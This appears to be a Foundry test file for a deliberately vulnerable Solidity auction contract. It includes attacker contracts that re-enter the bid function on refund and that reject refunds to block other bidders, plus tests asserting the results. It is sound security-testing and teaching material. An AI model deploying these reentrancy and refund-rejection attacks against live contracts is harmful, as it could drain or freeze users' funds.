
pragma solidity ^0.8.13;

import {Test} from "forge-std/Test.sol";
import {VulnerableRefundAuction} from "../src/VulnerableRefundAuction.sol";

contract ReentrantRefund {
    VulnerableRefundAuction public auction;
    uint256 public attackCount;

    constructor(VulnerableRefundAuction _auction) {
        auction = _auction;
    }

    function placeBid() external payable {
        auction.bid{value: msg.value}();
    }

    receive() external payable {
        if (attackCount == 0) {
            attackCount = 1;
            auction.bid{value: 3 ether}();
        }
    }
}

contract VulnerableRefundAuctionTest is Test {
    VulnerableRefundAuction public auction;

    address public victim = address(1);

    function setUp() public {
        auction = new VulnerableRefundAuction();
        vm.deal(victim, 10 ether);
    }

    function testDenialOfService() public {
        vm.prank(victim);
        auction.bid{value: 1 ether}();

        RejectRefund attacker = new RejectRefund();
        attacker.placeBid{value: 2 ether}(address(auction));

        vm.expectRevert(bytes("Refund failed"));

        vm.prank(victim);
        auction.bid{value: 3 ether}();

        assertEq(auction.highestBidder(), address(attacker));
        assertEq(auction.highestBid(), 2 ether);
    }

    function testReentrancyAttack() public {
        ReentrantRefund attacker = new ReentrantRefund(auction);
        vm.deal(address(attacker), 5 ether);

        vm.prank(victim);
        auction.bid{value: 1 ether}();

        attacker.placeBid{value: 2 ether}();

        vm.prank(victim);
        auction.bid{value: 2.5 ether}();

        assertEq(attacker.attackCount(), 1);
        assertEq(auction.highestBidder(), victim);
        assertEq(auction.highestBid(), 2.5 ether);
        assertEq(address(auction).balance, 3.5 ether);
    }
}

contract RejectRefund {
    function placeBid(address auction) external payable {
        VulnerableRefundAuction(auction).bid{value: msg.value}();
    }

    receive() external payable {
        revert("Reject refund");
    }
}

